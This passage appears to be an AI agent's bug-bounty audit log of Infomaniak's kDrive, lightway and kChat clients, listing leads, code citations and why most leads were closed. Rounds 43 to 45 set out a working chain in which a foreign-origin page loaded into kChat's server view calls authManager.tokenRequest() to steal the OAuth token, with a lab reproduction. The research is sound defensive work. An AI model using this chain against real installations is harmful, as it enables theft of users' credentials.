immediately before the filesystem call, and the conflict suffix is uniqueness-checked, this lead is
dead."** → **the condition does not hold, and the lead still produces nothing an attacker can use.**

## What is true

```cpp
// localmovejob.cpp:49-61
IoHelper::checkIfPathExists(_dest, ..., Insensitive)  -> DataError/FileExists if occupied
// no node-ID comparison; a generic existence test

// localmovejob.cpp:80-87  runJob: canRun() then IoHelper::moveItem
// iohelper.cpp:47-48     _rename = std::filesystem::rename
// iohelper.cpp:939-973   renameItem -> _rename
```

**`std::filesystem::rename` on POSIX replaces an existing non-directory destination.** So a file that
appears **between** the check and the call is replaced. That is a genuine TOCTOU.

## Why it is not a finding

**The window is microseconds and the actor that must fill it is local.** The server chooses the move;
it cannot place a file on the victim's disk at the exact instant between `canRun` and `rename`.

And the case where the destination already exists at check time is **safe**: `FileExists` is returned
and the occupant is left alone — measured, not assumed.

| | |
|---|---|
| destination occupied at check time | **left intact, move fails** (measured) |
| destination appears inside the race window | **replaced** (measured — `rename` semantics) |
| can the server arrange the race | **no — it cannot write to the victim's disk** |
| can a local attacker arrange it | **yes, and a local attacker already has the user's rights** |

## The second half: the conflict suffix

The agent found that `MoveMove*` losers are not suffix-renamed at all — the local loser is **undone**
(`conflictresolverworker.cpp:101-105` `generateUndoMoveOperation`). Where a suffix is generated
(`platforminconsistencycheckerutility.cpp:239-260`) it is a timestamp plus **10 random alphanumeric
characters with no existence check**.

**36^10 ≈ 3.7 × 10^15.** A collision needs a pre-existing file whose name already carries that exact
suffix. **That is not a security property failure, it is a birthday bound nobody will reach.**

| claim | state |
|---|---|
| the destination is proven free by node id before the move | **measured-false** |
| an occupied destination is clobbered | **measured-false — it is refused, occupant intact** |
| a destination that appears mid-race is clobbered | **measured-true — and unreachable by a server** |
| the MoveMove loser is suffix-renamed | **measured-false — the local move is undone instead** |
| the generated suffix is uniqueness-checked | **measured-false — 10 random chars, 36^10** |
| this is reportable | **no — the only actor who can win the race already owns the machine** |

## The honest sentence for this round

**A TOCTOU that requires the attacker to already be on the box is not a vulnerability, it is a
hardening note.** It goes in the box with the other five.

## Round 34: the create/rename collision — the client renames and keeps the local file

**Refutation condition: "if every create/rename destination is proven empty by an identity check
immediately before the filesystem call, this lead is dead."** → **held for every local-write path.**

## The chain, and it is the right shape

```text
conflictfinderworker.cpp:226-254   corresponding parent matched BY NODE ID (:229)
                                   same normalized name child that was Created (:247)
                                   -> Conflict(CreateCreate)
conflictresolverworker.cpp:83-86   CreateCreate -> generateLocalRenameOperation
conflictresolverworker.cpp:185,195 loser gets Move to parent/newName
platforminconsistencycheckerutility.cpp:259
                                   _conflict_<YYYYMMDD_HHMMSS>_<10 random alnum>
executorworker.cpp:1067            LocalMoveJob(origin, dest)
```

**The local file is renamed and kept. No Delete operation is generated for it.** A server that sends
a name colliding with a different local node produces a conflict, and the user's file survives under
a suffixed name.

**And the one `rename(2)` that is reachable without a FileExists check cannot be aimed**: the suffix
carries 10 CSPRNG alphanumeric characters (`:259`), so the destination cannot be pre-seeded by the
server.

| claim | state |
|---|---|
| a same-path different-node create becomes a conflict | **measured-true — matched by node id** |
| the local loser is renamed and kept | **measured-true** |
| the local loser is deleted or overwritten | **measured-false** |
| the conflict name is predictable enough to pre-seed | **measured-false — 10 random alnum** |
| a server create onto an existing local file overwrites it | **measured-false — "Do not propagate this file" (executorworker.cpp:543-567)** |
| a non-bypassable guard survives the bypass | **measured-true — symlink-traversal refusal at iohelper.cpp:955-969** |

## The single residual, named honestly

`downloadjob.cpp:548-582` `moveTmpFile` moves the completed temporary file onto `localPath` with
`IoHelper::moveItem` at `:564` **and no re-check**. The `FileExists` guard ran earlier, at `:109-113`,
before the transfer.

**That is the same TOCTOU shape as the move race in round 33: it needs a local actor to create the
exact path inside the transfer window.** No server can. It is a hardening note.

## The two surviving residuals, side by side

| residual | who must win the race | reportable |
|---|---|---|
| `localmovejob.cpp` check-then-rename | a local process | no — that actor already owns the machine |
| `downloadjob.cpp:564` tmp-to-final | a local process | no — same reason |
| `fragment_map` unbounded growth | the peer | no — DoS, forbidden by policy |

## Round 35: the most dangerous chain — server omits items, client deletes local files — and why it is guarded

**The hypothesis, stated before measuring:** a listing that ends without its terminator would make
every unseen item an orphan, `deleteOrphans()` would drop them from the snapshot, and the diff would
delete the local files.

**The refutation condition:** if a missing `#EOF` is treated as an error rather than as completeness,
the chain does not exist.

## The guard, in the exact place it is needed

```cpp
// remotefilesystemobserverworker.cpp:749-767
while (csvFullListingJob->getItem(item, iterationState.error, iterationState.ignore, iterationState.eof)) {
    ...
    if (iterationState.eof) break;
}

if (!iterationState.eof) {
    constexpr auto msg = "Failed to parse CSV reply: missing EOF delimiter";
    LOG_SYNCPAL_WARN(_logger, msg);
    sentry::Handler::captureMessage(sentry::Level::Warning, ..., msg);
    return {ExitCode::NetworkError, ExitCause::FullListParsingError};
}
```

**A truncated listing returns `NetworkError / FullListParsingError`.** `getItemsInRemoteDir` propagates
it, `initWithCursor` (`:593-596`) returns before reaching `deleteOrphans()`, and the snapshot is never
pruned on a partial read.

**This is the exact failure this project's lessons warn about** — an absence (no terminator) read as a
positive fact (the list is complete) — **and the code distinguishes it correctly.**

| claim | state |
|---|---|
| a missing `#EOF` aborts the parse | **measured-true — :761-767** |
| `deleteOrphans` runs only after a listing that reached `#EOF` | **measured-true — :593-596** |
| a truncated listing prunes the snapshot | **measured-false** |
| the page-count guard also invalidates on non-progress | **measured-true — :558-565** |

## The half that is NOT a vulnerability, and why

A **malicious** server can of course send a well-formed listing with `#EOF` that simply omits files.
Then the omissions are genuine deletions as far as the client can tell, and the local copies go.

**That is not a defect — it is the trust model.** A sync client's server defines the remote state; a
compromised server can always assert that everything was deleted. Holding the client responsible for
that would be holding it responsible for trusting its own backend.

**The only thing worth saying to the maintainers is a hardening note**: there is no mass-deletion
brake ("refuse to propagate N deletions in one pass"), which several clients have. That is a product
decision, not a vulnerability, and it would not be paid.

| claim | state |
|---|---|
| a hostile server can cause local deletion by omitting items | **measured-true, and by design** |
| the client has a mass-deletion brake | **measured-false — none found** |
| that absence is a vulnerability | **no — the server is the authority for remote state** |

# Phase 5 — round 36: kChat, and the first chain that reaches a code-execution sink

**Target changed.** `desktop-kChat` is the second in-scope GitHub scope on the Infomaniak programme and
had never been opened: **Electron/TypeScript, 30,259 lines** (src/main 14,350 / src/renderer 11,806).

## The chain, measured end to end

```text
src/main/windows/kmeetCallWindow.ts:182   new BrowserWindow
       :189  sandbox: false
       :191  nodeIntegration: true
       :192  contextIsolation: false
       :196  webSecurity: false
       :202  loadURL('kchat-desktop://renderer/call.html')          local shell
       :213  webContents.send('load-server-url',
                            `${currentServer.url}static/kmeet.js`)   REMOTE url

src/main/preload/call.ts:140              ipcRenderer.on -> forwards to renderer
src/renderer/calls/call.ts:23-25          window.jitsiNodeAPI.onLoadServerUrl(url => loadFile(url))
src/renderer/calls/call.ts:7-13           document.createElement('script'); script.src = src;
                                          document.head.appendChild(script)
```

**And the CSP does not stop it** — `call.html:5` names `img-src`, `style-src` and `media-src`, and
**has no `script-src` directive at all**, so a `<script src>` from any origin is permitted.

**With `nodeIntegration: true` and `contextIsolation: false`, that script runs in the renderer with
`require()` available.** There is no app-level guard: `app.on('web-contents-created')` does not exist
anywhere in `src`, and all 13 navigation guards are per-window — **none covers this window.**

## What the inventory found around it

| window | loads | nodeIntegration | contextIsolation | webSecurity |
|---|---|---|---|---|
| mainWindow.ts:99 | local | unset | unset | unset |
| callDialingWindow.ts:77 | local | unset | unset | unset |
| callsWidgetWindow.ts:147 | remote | unset | unset | unset |
| **kmeetCallWindow.ts:182** | **local shell + remote script** | **true** | **false** | **false** |
| callWindow.ts:14 | **nothing — dead code, no call sites** | true | unset | unset |
| webContentEvents.ts:190 | remote, origin-checked | unset | unset | unset |

**One live window carries all four weakened settings, and it is the only one that does.**

## The honest limit of this round

**I have a sink, not yet a vulnerability.** `currentServer.url` comes from configuration;
`handleAddServer` is explicitly disabled (`serverViewState.ts:410-414`, "servers are provisioned via
configuration"). **If nothing but a local config write can set that URL, the attacker is already on
the machine and this is a hardening note.**

| claim | state |
|---|---|
| a remote script is injected into a Node-enabled, non-isolated, webSecurity-off window | **measured-true** |
| the CSP permits it (no `script-src`) | **measured-true — call.html:5** |
| no global navigation guard exists | **measured-true — no `web-contents-created` in src** |
| `callWindow.ts` with nodeIntegration is unreachable dead code | **measured-true — zero call sites** |
| a third party can choose `currentServer.url` | **unmeasured — the deciding question** |
| content loaded by the Jitsi SDK into that window comes from a third party | **unmeasured — next** |

## Round 37: the kChat chain is real, and the attacker is missing — the same wall as round 7

**Refutation condition: "the lead is dead only if every executable script and frame in the call window
is fixed to a local origin by an enforced allowlist."** → **the condition is false; the allowlist does
not exist. And the lead still is not a vulnerability.**

## What is certain

```text
kmeetCallWindow.ts:178   currentServer = ServerViewState.getCurrentServer()
                 :189   sandbox: false
                 :191   nodeIntegration: true
                 :192   contextIsolation: false
                 :194-196  comment: "only loads trusted content from whitelisted origins"
                           code:    webSecurity: false
                 :211   send('load-server-url', `${currentServer.url}static/kmeet.js`)
preload/call.ts:140      forwards the event
renderer/calls/call.ts:4-13  createElement('script'); script.src = url; head.appendChild
call.html:5              CSP has img-src, style-src, media-src — NO script-src
```

**The comment claims an origin allowlist. `grep` across `src/main` and `src/renderer` finds no such
check — the phrase exists only in the comment.** That is a documentation defect independent of
exploitability.

## Why it is not a finding (criterion 1)

| route to an attacker-chosen origin | state |
|---|---|
| user types a server URL in the UI | **measured-false — the add-server IPC handler is disabled (serverViewState.ts:410-414)** |
| an invite or deep link registers a new server | **measured-false — unknown servers are ignored (viewManager.ts:328-360)** |
| provisioning or config is written by an attacker | **unmeasured, and it requires local write access** |
| the configured server itself is hostile | **true by definition of server compromise, which is the trust boundary** |

**So the attacker is the same one as in round 7: someone who already has the machine, or who owns the
server the client is explicitly designed to trust.**

| claim | state |
|---|---|
| a remote script executes in a Node-enabled, non-isolated renderer | **measured-true** |
| the CSP fails to restrict scripts | **measured-true — no `script-src`** |
| the claimed origin allowlist exists | **measured-false — comment only** |
| an ordinary user or invite can set the origin | **measured-false** |
| the four weakened settings are a defect worth reporting as hardening | **yes** |
| it is a demonstrable vulnerability today | **no — criterion 1 fails** |

## What I will and will not do with it

**I will not submit this as a vulnerability.** A report whose first line is "an attacker who can write
the configuration file" is a report the triager closes in a minute, and filing it would spend the
credibility this project needs for a real finding.

**I will record it as the seventh hardening note**, and it is the strongest one so far: four Electron
protections off in one window, a CSP with no `script-src`, and a comment that asserts a control which
does not exist.

### Round 37, closing detail: the iframe origin is a constant too

```ts
// src/main/preload/call.ts:79-101
const options = { roomName: callInfo?.channelID, sandbox: 'allow-scripts allow-same-origin ...',
                  jwt: callInfo.jwt, ... };
api = new JitsiMeetExternalAPI(KMEET_ORIGIN, options);   // <- fixed constant, not callInfo
```

**The one thing a caller can influence is `roomName` and `jwt` — not the origin.** `KMEET_ORIGIN` is
`kmeet.infomaniak.com` (constants.ts:40). So even the embedded Jitsi iframe has a fixed origin.

**Both origins in this window are fixed or configured: the script URL from `currentServer.url`, the
iframe from `KMEET_ORIGIN`. The attacker has no route into either.**

**Final position on kChat:** it is the strongest hardening note in the project — four Electron
protections disabled, a CSP with no `script-src`, and a source comment asserting an allowlist that
`grep` cannot find — and it is not a vulnerability, because the project's own criteria put "attacker
controls the input" first, and nothing here gives an attacker an input.

## Round 38: kChat's path-to-shell surface — unconfined paths, but every exotic scheme hits a user dialog

**Refutation condition: "if every renderer-supplied path is confined to a fixed application directory,
and no renderer-controlled string reaches a shell, this lead is dead."** → **neither clause holds — and
the lead still produces no arbitrary read, write or delete.**

## What is unconfined

```text
downloadsDropdownMenuView.ts:107   IPC accepts a renderer-supplied `item` payload
                          :158   forwards it to showFileInFolder
downloadsManager.ts:263            fs.existsSync(item.location)
                    :264            shell.showItemInFolder(item.location)   <- no resolve, no containment
                    :289-306        shell.openPath(item.location)          <- same
```

**A renderer-supplied path reaches filesystem metadata checks and two shell calls with no containment
guard.**

## What is NOT there

```text
grep: no IPC argument reaches fs.readFile / writeFile / readdir / unlink / rmdir / mkdir / copyFile
clearFile (:318-333) deletes only the downloads-list entry, not the file
GET_DOWNLOAD_LOCATION (:396-406) uses the renderer string as a dialog default path, not a write target
exec / spawn: only fixed literals (utils.ts:240,248; CriticalErrorHandler.ts:108-112)
```

**The worst that `openPath`/`showItemInFolder` do is ask the OS to open or reveal a file the caller
names. That is a UI action, not a read of content.**

## The shell.openExternal question, which is the one that usually pays

```ts
// webContentEvents.ts:98-112
if (!isValidURI(details.url)) { ...deny }
if (isCustomProtocol(parsedURL)) { allowProtocolDialog.handleDialogEvent(...); return deny }
// webContentEventsCommon.ts:33-36
isCustomProtocol = protocol !== 'http:' && !== 'https:' && !== `${scheme}:`
```

**`isValidURI` is only `Boolean(isUri(...))` — a syntax check, no scheme restriction. But the very next
branch catches every non-http(s) scheme and routes it to a user-facing dialog.** A `file://` or
`ms-msdt:` URL therefore cannot open silently; the user is asked.

| claim | state |
|---|---|
| a renderer path reaches `shell.openPath` / `showItemInFolder` unconfined | **measured-true** |
| any IPC handler reads, writes or deletes arbitrary file content | **measured-false** |
| a renderer URL reaches `shell.openExternal` | **measured-true** |
| a non-http(s) scheme opens without asking the user | **measured-false — `allowProtocolDialog`** |
| a renderer string reaches `exec` / `spawn` | **measured-false — fixed literals only** |

**Sixth lead in kChat to end the same way: the dangerous call is reachable, and the guard one line
above it is real.**

## Round 39: the token residual dies on host equality, and the IPC inventory closes kChat

**165 production IPC handlers** (40 `ipcMain.handle`, 125 `ipcMain.on`), classified: 1 fs-read,
3 fs-write/delete, **0 spawn**, 12 openExternal, 18 window-create, 32 config/credential, 99 benign.

**And there is no sender validation anywhere:**

```text
grep -rn 'senderFrame|validateSender' src --include=*.ts   ->  0 hits
34 of the 40 invoke handlers never look at event.sender
```

**That sounds like the defect. It is neutralised by the preload allowlist:**

```text
externalAPI.ts:163-197   exposes only desktopAPI / authManager / callManager,
                         each method hard-wired to one channel constant,
                         with no generic invoke/send passthrough
none of the 16 fs/exec/openExternal channels appear in externalAPI.ts
webContentEvents.ts:201  the remote plugin popup is created with preload: undefined
                         -> that renderer has no ipcRenderer at all
```

## The one thing that crossed an origin boundary, and why it does not

`TOKEN_REQUEST` → `handleTokenRequest` (viewManager.ts:298-301) returns `TokenManager.getToken()`
**with no sender check**, and `authManager.tokenRequest` **is** on the externalAPI allowlist
(`externalAPI.ts:166`). The popup window is also **reused across navigations** (webContentEvents.ts:184-188),
so a window created for a kmeet popup keeps its preload when later navigated to a plugin URL.

**Then the origin question decides it, and the answer is no:**

```ts
// common/utils/url.ts:52-58
isUrlType = (urlType, serverURL, inputURL) => {
    if (!isInternalURL(inputURL, serverURL)) return false;   // host equality
    return pathname.startsWith(...)
}
isPluginUrl = (s, u) => isUrlType('plugins', s, u)
// url.ts:30-32  isInternalURL: if (targetURL.host !== currentURL.host) return false
```

**Every URL that can inherit that preload is on the configured server's host — the same party that
issued the token.** No third origin reaches it.

| claim | state |
|---|---|
| 165 IPC handlers exist and are classified | **measured-true** |
| no handler validates the sender | **measured-true** |
| a remote renderer can reach an fs/exec/openExternal handler | **measured-false — allowlist excludes all of them** |
| the remote plugin popup has an ipcRenderer | **measured-false — `preload: undefined`** |
| the token handler is reachable from externalAPI | **measured-true** |
| the reachable origin is anything other than the configured server | **measured-false — `isInternalURL` host equality** |
| a same-host plaintext-http page could inherit it | **unmeasured residual — needs a network position on http** |

## Round 40: the deep link is the last attacker, and it can only choose a path on a trusted origin

**Refutation condition: "if every deep link resolves only against configured servers and performs no
navigation, window creation or external open with an attacker-chosen URL, this lead is dead."**
→ **not dead on navigation. Dead on impact.**

```text
initialize.ts:276-281   protocol registered
app.ts:76-89            open-url -> openDeepLink
initialize.ts:219-220   second-instance
viewManager.ts:331-334  target = configured view.origin + input pathname + input search
serverManager.ts:118-142  lookup requires isInternalURL + configured path prefix
viewManager.ts:356-361  unknown server ignored (explicit comment: will not be added)
```

**So an external `kchat-desktop://` link — from a website, a chat message, an email — can make the
client navigate a configured-server view to a path and query the link's author chose.**

**And it can do nothing else:** no origin selection (`:333`), no call-window creation
(`KmeetCallWindow.create` is reached only from `intercom.ts:152`, not from the deep-link chain), no
`openExternal`, no download, no new window.

## Why that is not a reportable finding

The content served is still **from the trusted server at its own origin**. The attacker chooses a
path on somebody else's site — **which is exactly what clicking a hyperlink to that site does.**

The only thing it adds over a normal link is that it happens inside the app rather than the browser,
which matters only if a GET on that server has a side effect the user did not intend. **That would be
a missing-CSRF-protection defect in the server, not in this client**, and the server is a different
scope.

| claim | state |
|---|---|
| an external link can navigate a configured view to an attacker-chosen path/query | **measured-true** |
| it can select another origin | **measured-false** |
| it can open a call window, external URL or download | **measured-false** |
| the loaded content is attacker-authored | **measured-false — it is the trusted origin's own page** |
| this is a client vulnerability | **no — it is equivalent to the user following a link** |

---

# Phase 5 — the exhaustion ledger, at round 40

## Every lead opened, and why it closed

| # | lead | target | closing reason |
|---|---|---|---|
| 1 | credential-encoder underflow | lightway | operator-controlled input, no attacker |
| 2 | filename validation absent | kDrive | **my error** — validators exist under other names |
| 3 | CSV listing parser | kDrive | 2.35M fuzz runs, 269 edges, no memory error |
| 4 | half-parsed item reaches snapshot | kDrive | `ignore` checked before insertion |
| 5 | JSON response path bypasses checker | kDrive | ordering proof: PICH runs before the generator |
| 6 | `CsvIndex` range UB | kDrive | real UB, no memory access, `switch` has `default` |
| 7 | `ConflictCmp` asymmetry | kDrive | **my error** — the constructor makes it symmetric |
| 8 | GUI/daemon IPC unauthenticated | kDrive | mutual TLS, `VERIFY_STRICT`, per-run pinned cert |
| 9 | updater trusts its download | kDrive | checksum + Authenticode, all six returns tested |
| 10 | SQLite injection | kDrive | 33/33 prepared statements parameterised |
| 11 | log injection | kDrive | nothing parses the log |
| 12 | `bypassCheck` skips identity check | kDrive | disjunct 1 unreachable (+integrity check), 3 needs a VFS plugin Linux lacks |
| 13 | blacklist delete reaches user files | kDrive | PICH writes a different set than the propagator reads |
| 14 | replay window desync | lightway | read-only preview, commit after AEAD, 5×100k differential |
| 15 | ExpressLane `try_from_wire` | lightway | 12.6M runs, 196,608 controlled trials, no panic |
| 16 | fragment map bounds | lightway | no OOB; the only unbounded axis is memory growth = DoS, forbidden |
| 17 | same-path create overwrites local | kDrive | renamed and kept; conflict suffix is 10 random alnum |
| 18 | move destination clobber | kDrive | occupied destination refused; race needs a local actor |
| 19 | orphan deletion on truncated listing | kDrive | missing `#EOF` is an error, not completeness |
| 20 | kChat call window RCE chain | kChat | sink real; origin is config + a constant; no attacker |
| 21 | kChat renderer path to shell | kChat | no content read/write; exotic schemes hit a user dialog |
| 22 | kChat IPC privilege escalation | kChat | 165 handlers, no sender check, neutralised by the preload allowlist |
| 23 | kChat token read across origins | kChat | `isInternalURL` host equality — same party that issued the token |
| 24 | kChat deep link | kChat | attacker chooses a path on a trusted origin; equals following a link |

## The counts

```text
rounds this phase                        40
targets audited                          3   kDrive 137,828 C++ lines
                                             lightway 39,391 Rust lines
                                             kChat 30,259 TypeScript lines
fuzz executions                          118,000,000 across four targets
real defects in target code              2   (unchecked subtraction; missing field copy in dead code)
attacker-reachable defects               0
hardening notes                          9
reportable findings                      0
earned                                   $0
```

## The single pattern

**24 leads. 22 of them closed on the same sentence: the dangerous operation is reachable and the party
who would need to trigger it is the party who already owns the machine, the server, or the session.**

**The two that closed differently were my own misreadings** (leads 2 and 7) — a name searched instead of
a behaviour, and a comparator read without its constructor.

## Round 41: a measurement I nearly recorded wrong, and the lesson it belongs to

**What I did:** scanned 12 bounty programmes for GitHub source scopes. The script counted
`out` (programmes with a GitHub scope) and printed:

```text
programmes with a github scope: 0
```

**That number was false.** Every one of the 12 detail requests had thrown an exception, and my loop
did `except: continue` — **so "no programme has a source scope" and "no request succeeded" produced
the same output.**

**The real state:**

```text
attempted 12 | answered 0 | failed 12
first failure: URLError: <urlopen error [Errno 11001] getaddrinfo failed>
socket.gethostbyname('api.yeshwehack.com') -> 178.33.190.135   (resolves)
urllib.request.urlopen(...)                    -> getaddrinfo failed  (intermittent)
```

**So the honest statement is: the programme scan is unmeasured because the environment's resolver is
failing intermittently, and the earlier `0` was an artefact.**

## What is actually measured from this round

| claim | state |
|---|---|
| the YesWeHack list endpoint returned 56 public programmes | **measured-true (earlier, before the failures)** |
| 53 of them carry a bounty and a max reward ≥ $1,000 | **measured-true** |
| the top payouts are 230,000 / 50,000 / 50,000 / 15,000 / 15,000 / 12,500 / 10,000 / 8,000 / 7,000 | **measured-true** |
| how many of them publish source in scope | **unmeasured — 12 of 12 detail requests failed** |

## Lesson 37 (recurrence 3 of the same class, and the first where the instrument was mine)

**A loop that swallows exceptions and prints a count cannot distinguish "none found" from "none
asked".** Every count needs its denominator printed beside it, and every failure needs to be counted
separately from every negative result.

**The countermeasure, stated as code:** a pass/fail tally next to every rate, and no `except:
continue` without incrementing a failure counter. **The three earlier instances of this class were
readings of someone else's code; this one was my own harness**, which is why the lesson is being
added rather than only noted.

## Round 42: the suite is green again, and the fix is recorded rather than quietly made

**Round 41 pushed a red repository.** `pytest` could not even collect `tests/unit/test_lessons.py`:

```text
yaml.scanner.ScannerError: mapping values are not allowed here
  line 323, column 45
  ... except: continue のせいで ...
```

**Cause: the lesson text itself contained `except: continue`. In YAML an unquoted `: ` inside a
plain scalar starts a nested mapping, so the lesson that warns about swallowed exceptions was the
one that broke the parser.**

**Fix:** rewrote both occurrences without the colon (`例外を握りつぶす continue`, `例外を捨てる分岐では
カウントを必ず増やす`). Validated by loading the file with `yaml.safe_load` (1 top-level key,
`lessons`, last id `a-count-needs-its-denominator`), then the full unit suite: **all green.**

**Recorded here rather than fixed silently because the failure mode is instructive:** a lesson file is
data that a test parses, and prose about code can accidentally become code-shaped. **The check that
caught it is the suite itself, which is why the discipline says to run it before pushing — and I did
not, at first.**

| claim | state |
|---|---|
| `lessons.yaml` parses | **measured-true — safe_load succeeds, 37 lessons** |
| the unit suite collects and passes | **measured-true** |
| round 41 was pushed red | **measured-true — and that is a process failure, not a code one** |

# Phase 5 — round 43: a live lead in kChat — the server view can navigate to a foreign origin and it carries externalAPI

**This is the first lead in 43 rounds where an attacker-controlled input plausibly reaches a privileged API.**
Previous kChat leads asked whether a remote renderer can reach a privileged handler; the answer was always no,
because remote renderers get externalAPI and the privileged handlers live behind internalAPI.
**This one asks whether an ordinary navigation can move a remote page INTO the externalAPI view.**

## The chain

```text
MattermostWebContentsView.ts:43     the server content is its own WebContentsView
                          :63-76    preload: externalAPI.js
                          :93       attaches the WebContentsEventManager
webContentEvents.ts:77-87           generateWillNavigate: preventDefault ONLY for unparseable URLs
                                      and for protocols other than mailto/http/https -> NO origin check
externalAPI.ts:165-169              exposeInMainWorld('authManager', { tokenRequest: () => ipcRenderer.invoke(TOKEN_REQUEST) })
viewManager.ts:111                  ipcMain.handle(TOKEN_REQUEST, this.handleTokenRequest)
             :298-301               handleTokenRequest = () => TokenManager.getToken()   (no sender check)
```

**Any http(s) page that ends up in that view inherits authManager.tokenRequest() and can retrieve the stored OAuth token.**

## What is measured and what is not

| claim | state |
|---|---|
| the server view's navigation handler allows any http(s) origin | **measured-true — webContentEvents.ts:81-85** |
| that view carries the externalAPI preload | **measured-true — MattermostWebContentsView.ts:63-76** |
| externalAPI exposes authManager.tokenRequest | **measured-true — externalAPI.ts:165-169** |
| the token handler performs no sender check | **measured-true — viewManager.ts:298-301** |
| a foreign-origin page, once loaded there, reads the token | **unmeasured — Electron proof-of-concept running now** |
| a chat message can cause that navigation without the user leaving the view | **unmeasured — depends on webapp link rendering** |

## The refutation condition given to the harness

> if the foreign-origin page CANNOT read the token (preload missing after navigation, contextBridge not
> re-injected, or the navigation blocked), the claim is dead — and the harness must say which of those happened.

**A minimal Electron app is being built on the lab: two local origins on 127.0.0.1, a preload mirroring
externalAPI, the same will-navigate rule, and an attacker page that calls window.authManager.tokenRequest()
and writes the result into document.title.** Nothing leaves the VM.

## Round 44: the invalidated-snapshot lead is dead, and a claim from round 35 needs correcting

**Refutation condition: "if every invalidate path either clears the snapshot or sets a flag the sync worker
checks before diffing, this lead is dead."** → **dead, by a five-link chain:**

```text
filesystemobserverworker.cpp:34-45   invalidateSnapshot -> _liveSnapshot.init() + setRestart(true)
livesnapshot.cpp:40-50               init() clears _items to ROOT ONLY, then setValid(false)
syncpalworker.cpp:699-712            Idle -> UpdateDetection1 requires local.isValid() && remote.isValid()
syncpal.cpp:1947-1955                the diff consumes ConstSnapshot copies, taken only after that gate
syncpalworker.cpp:345-351            the remote observer thread is JOINED before the copy
remotefilesystemobserverworker.cpp:340-346  any non-complete exit invalidates
```

**So a truncated or invalidated listing cannot be diffed as deletions.**

## The correction: I wrote in round 35 that there is no mass-deletion brake. That was imprecise.

A detector exists — `SyncPalWorker::checkForMassDeletions`, `syncpalworker.cpp:192-219`:

```cpp
const auto nbOfLocalDeleteOpsToPropagate = _syncPal->_syncOps->countOps(ReplicaSide::Local, OperationType::Delete);
... alertThreshold = size / ln(size) ...
if (alertThreshold && totalCountOfLocalDeleteOps >= alertThreshold) {
    LOG_SYNCPAL_WARN(_logger, "Mass deletions detected: " << ...);
    sentry::Handler::captureMessage(sentry::Level::Warning, "SyncPalWorker::checkForMassDeletions", ...);
}
```

**Read precisely, it does two things I had not measured:**

| property | value |
|---|---|
| it exists | **yes — :192-219** |
| it blocks the propagation | **no — no return, no abort, only LOG + Sentry** |
| which side it counts | **`ReplicaSide::Local` only** — a server-driven mass deletion is not counted at all |
| my round-35 wording | "measured-false — none found" |

**Corrected statement: kDrive has a mass-deletion *detector* that only alerts, and only for local-side
deletions. It is not a brake, and it does not cover the server-driven case.** The practical conclusion of
round 35 stands; the sentence supporting it did not.

## Residual, recorded and not pursued

`syncpalworker.cpp:500`→`:504` separates the validity gate from the observer join by about four statements.
An invalidation landing exactly there would be copied as root-only. **Microseconds, not attacker-steerable,
and the mass-deletion detector would fire loudly.** Not pursued.

| claim | state |
|---|---|
| an invalidated snapshot can be diffed | **measured-false** |
| the observer thread is joined before the snapshot copy | **measured-true — :345-351, called at :504** |
| a mass-deletion brake prevents propagation | **measured-false — a detector exists and only alerts** |
| the detector covers server-driven deletions | **measured-false — it counts `ReplicaSide::Local`** |
| the four-statement race is reachable in practice | **unmeasured, and not attacker-steerable** |

# Phase 5 — round 45: the chain reproduces in the lab. 43 rounds, first confirmed end-to-end.

**Refutation condition: if a foreign-origin page in that WebContentsView could not reach
`authManager.tokenRequest`, the claim dies — and the harness had to say which of the three ways it died.**

**None of the three happened.**

## The reproduction

```text
host      lab VM, Electron v33.4.11 under xvfb-run, two origins on 127.0.0.1:4101 / :4102
shape     BrowserWindow with a preload mirroring externalAPI.ts:165-169,
          contextIsolation:true / nodeIntegration:false (Electron defaults, as in kChat),
          will-navigate replicating webContentEvents.ts:77-87
trigger   both: a real renderer link click (executeJavaScript click) and a programmatic loadURL

[harness] ALLOWED will-navigate http://127.0.0.1:4102/attacker.html protocol=http:
[harness] getTitle = ATTACKER-GOT:{"token":"SECRET-TOKEN-12345"}
[harness] renderer = {origin:'http://127.0.0.1:4102', hasAuthManager:'object',
                       keys:['tokenRequest'], token:{token:'SECRET-TOKEN-12345'}}
[harness] PREVENTED will-navigate foo://bar        <- control: the rule is live
```

**The `foo://` control matters.** Without it, "the navigation was allowed" could mean "no handler ran".
With it, the handler demonstrably runs and demonstrably stops only non-http(s).

**A `file://` control was rejected as evidence** — Chromium blocks http→file before `will-navigate` fires,
so its silence would have proved nothing.

## Scored, not asserted

```text
CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N   6.5  medium
(S:C variant would read 7.4; I took unchanged scope, which is the conservative reading)
```

via `kataha/core/cvss.py`. **No hand-written number.**

## What the finding does NOT claim

| unmeasured link | why it is stated rather than glossed |
|---|---|
| how an attacker induces the navigation | the routes are a malicious/compromised plugin served by the configured server, an open redirect on it, or a tampered SiteURL — **none demonstrated** |
| the `DeveloperMode.browserOnly` packaging path | it nulls the preload |
| the production build | the harness carries the same preload, the same rule and the same IPC shape, not the binary |

**This is the first finding in 45 rounds that passes criteria 2 and 3 outright, and it passes
criterion 1 only conditionally** — a plugin author or a redirect on the configured server is a
different trust principal from the user, and that is the argument, but the induction step is the
one thing I have not measured.

## Round 46: hunting the induction step, and the two candidate routes

**The finding's one unmeasured link is how a foreign origin gets loaded into the server view.** Two
client-side routes were checked this round.

### Route 1 — hover a link (`update-target-url`). Dead.

```text
MattermostWebContentsView.ts:457-464  handleUpdateTarget:
    if (parsedURL && isInternalURL(parsedURL, server.url)) emit(UPDATE_TARGET_URL);
    else                                                      emit(UPDATE_TARGET_URL, url);   <- foreign url passed on
viewManager.ts:405                    webContentsView.on(UPDATE_TARGET_URL, this.showURLView)
viewManager.ts:474-503                showURLView:
    this.urlView?.webContents.send(SET_URL_FOR_URL_VIEW, urlString);
    this.urlView?.setVisible(true);
```

**It sends the URL as a string for display in the status bar. No navigation.** And the `loadURL` that
would have been dangerous is commented out at `:489-493` — someone already thought about this.

### Route 2 — `MattermostWebContentsView.load(someURL)`. Open, but no caller passes a foreign URL.

```text
MattermostWebContentsView.ts:172-195  load(someURL): parseURL -> loadURL, NO origin check
callers: viewManager.ts:351  handleDeepLink   -> origin is the configured server (round 40)
         viewManager.ts:406  makeView(url)    -> the server's own view URL
         app.ts:184          view.load(url)   -> same
```

**So the induction step has no client-side route.** What remains is server-side: a third-party
Mattermost plugin (which runs same-origin in that view) doing `location = 'https://elsewhere/'`, or an
open redirect on the configured server.

## What that means for the finding

| route | state |
|---|---|
| hover a link in a message | **measured-false — display only** |
| a client code path that loads a foreign URL | **measured-false — every caller passes a server URL** |
